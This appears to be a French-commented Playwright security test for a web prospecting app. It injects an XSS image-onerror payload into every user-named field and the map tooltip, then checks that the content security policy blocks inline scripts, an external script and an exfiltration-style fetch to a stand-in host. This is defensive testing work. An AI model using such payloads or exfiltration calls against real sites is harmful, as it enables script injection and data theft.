"""Un nom piégé ne s'exécute nulle part, carte comprise, et un script étranger ne se charge pas.

Lancer depuis la racine du dépôt : python3 tests/securite.py
"""
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).parent))
import parcours as base  # noqa: E402
import equipe as eq  # noqa: E402
import jeu_demo as demo  # noqa: E402
from playwright.sync_api import sync_playwright  # noqa: E402

PIEGE = '<img src=x onerror="window.__piege=(window.__piege||0)+1">'


def surveiller(page, erreurs, nom):
    eq.surveiller(page, erreurs, nom)
    page.add_init_script("window.__refus = []; document.addEventListener('securitypolicyviolation', (e) => window.__refus.push(e.violatedDirective + ' ' + e.blockedURI));")


def sain(page, ou):
    assert page.evaluate("() => window.__piege || 0") == 0, "le nom piégé s'est exécuté : " + ou
    assert page.evaluate("() => document.querySelectorAll('img[src=\"x\"]').length") == 0, "le nom piégé est entré comme une balise : " + ou


def main():
    s = base.serveur()
    url = "http://127.0.0.1:%d/index.html" % s.server_address[1]
    erreurs = []
    with sync_playwright() as p:
        eq.nav_devices.update(p.devices)
        nav = p.chromium.launch()

        # 1. Tout ce qu'une personne peut nommer porte une balise piégée. On passe partout, et on survole les points de la carte.
        faux = eq.FauxSupabase()
        mail, mdp, membres = demo.remplir(faux)
        esp = faux.demo["espace"]
        prospects = [k for k in faux.objets if k[1] == "prospect"]
        garde = {o["donnees"]["prospectId"] for k, o in faux.objets.items() if k[1] == "rdv" and o["donnees"].get("prospectId")}
        for k in prospects:
            o = faux.objets[k]
            if k[2] not in garde and int(k[2][:9]) % 7:
                del faux.objets[k]
                continue
            o["donnees"].update(nom=PIEGE + o["donnees"]["nom"], enseigne="", dirigeant=PIEGE, ville=o["donnees"]["ville"], activite=PIEGE + o["donnees"]["activite"], adresse=PIEGE)
        for k, o in list(faux.objets.items()):
            d = o["donnees"]
            if k[1] in ("campagne", "commercial"):
                d["nom"] = PIEGE + d["nom"]
            if k[1] == "campagne":
                d["ids"] = [x for x in d["ids"] if (esp, "prospect", x) in faux.objets]
                d.update(description=PIEGE, script=PIEGE + "{entreprise}")
            if k[1] == "rdv":
                d.update(titre=PIEGE, note=PIEGE)
            if k[1] == "etat":
                d.update(note=PIEGE, groupe=PIEGE if int(k[2][:9]) % 3 == 0 else "")
        faux.espaces[esp]["nom"] = PIEGE
        for q in faux.espaces[esp]["equipes"].values():
            q["nom"] = PIEGE + q["nom"]
        faux.poser(esp, "message", "m-piege", {"fil": "bu", "texte": PIEGE, "par": PIEGE, "uid": membres["Inès"]["uid"], "le": eq.maintenant_iso(), "a": []}, membres["Inès"]["uid"])
        ctx = eq.contexte(nav, faux, False)
        a = ctx.new_page()
        surveiller(a, erreurs, "Serhat")
        demo.se_connecter(a, url, mail, mdp)
        a.wait_for_timeout(1500)
        for o in ("aujourdhui", "prospects", "phoning", "agenda", "pilotage", "messages"):
            b = a.locator("#o-" + o)
            if b.count() and b.is_visible():
                b.click()
                a.wait_for_timeout(900)
                sain(a, o)
        a.locator("#o-prospects").click()
        a.wait_for_timeout(1200)
        a.locator("#v-prospects .rang").first.click()
        a.wait_for_timeout(700)
        sain(a, "la fiche")
        a.keyboard.press("Escape")
        # Le nom s'affiche aussi au survol d'un point de la carte, dessiné sur une toile : une seule entreprise, et la souris balaie la carte.
        seul = eq.FauxSupabase()
        mail2, mdp2, _ = demo.remplir(seul)
        cles = [k for k in seul.objets if k[1] == "prospect"]
        for k in [k for k in seul.objets if k[1] in ("etat", "appel", "rdv", "campagne")] + cles[1:]:
            del seul.objets[k]
        seul.objets[cles[0]]["donnees"].update(nom=PIEGE, enseigne="")
        ctx1 = eq.contexte(nav, seul, False)
        v = ctx1.new_page()
        surveiller(v, erreurs, "Survol")
        demo.se_connecter(v, url, mail2, mdp2)
        v.locator("#o-prospects").click()
        # Rien d'autre que le point n'est dessiné sur la toile : ses pixels pleins disent où passer la souris. On attend que la carte
        # finisse de se placer : la position du point ne change plus d'une lecture à l'autre.
        position = """() => { for (const t of document.querySelectorAll('#plan canvas')) { const c = t.getContext('2d'), d = c.getImageData(0, 0, t.width, t.height).data, r = t.getBoundingClientRect();
            let sx = 0, sy = 0, n = 0; for (let i = 3; i < d.length; i += 4) if (d[i] > 200) { const k = (i - 3) / 4; sx += k % t.width; sy += Math.floor(k / t.width); n++; }
            if (n) return [r.left + sx / n * r.width / t.width, r.top + sy / n * r.height / t.height, n]; } return [0, 0, 0]; }"""
        avant, x, y = None, 0, 0
        for _ in range(30):
            v.wait_for_timeout(300)
            x, y, n = v.evaluate(position)
            if n and avant == (round(x), round(y)):
                break
            avant = (round(x), round(y))
        bulle = v.locator(".leaflet-tooltip")
        v.mouse.move(x - 40, y - 40)
        v.wait_for_timeout(120)
        # La carte ne regarde la souris que toutes les 32 ms : on repasse sur le point jusqu'à ce qu'elle l'ait vue.
        for k in range(12):
            v.mouse.move(x + k % 2, y)
            v.wait_for_timeout(80)
            if bulle.count():
                break
        assert bulle.count() and "<img" in bulle.first.inner_text(), ("l'info-bulle au nom piégé n'a pas été vue", x, y, n)
        v.wait_for_timeout(400)
        sain(v, "le survol de la carte")
        ctx1.close()
        print("Un nom piégé se lit comme du texte, partout, carte comprise.")

        # 2. Les règles de chargement : ni script, ni geste en ligne, ni adresse étrangère. Et l'outil n'en enfreint aucune en temps normal.
        assert a.evaluate("() => window.__refus") == [], a.evaluate("() => window.__refus")
        erreurs.clear()
        a.evaluate("""() => {
            const d = document.createElement('div'); d.innerHTML = '<img src="data:," onerror="window.__piege = 9">'; document.body.appendChild(d);
            const e = document.createElement('script'); e.textContent = 'window.__piege = 9'; document.body.appendChild(e);
            const f = document.createElement('script'); f.src = 'https://exemple.org/x.js'; document.body.appendChild(f);
        }""")
        parti = a.evaluate("() => fetch('https://exemple.org/vol?x=1').then(() => 'parti', () => 'bloqué')")
        a.wait_for_timeout(400)
        assert parti == "bloqué" and a.evaluate("() => window.__piege || 0") == 0, parti
        assert len(a.evaluate("() => window.__refus")) >= 4, a.evaluate("() => window.__refus")
        erreurs.clear()
        ctx.close()
        print("Règles de chargement : rien d'étranger ne s'exécute ni ne part.")

        nav.close()
    assert not erreurs, erreurs
    print("Gonyali : protections OK.")


if __name__ == "__main__":
    main()
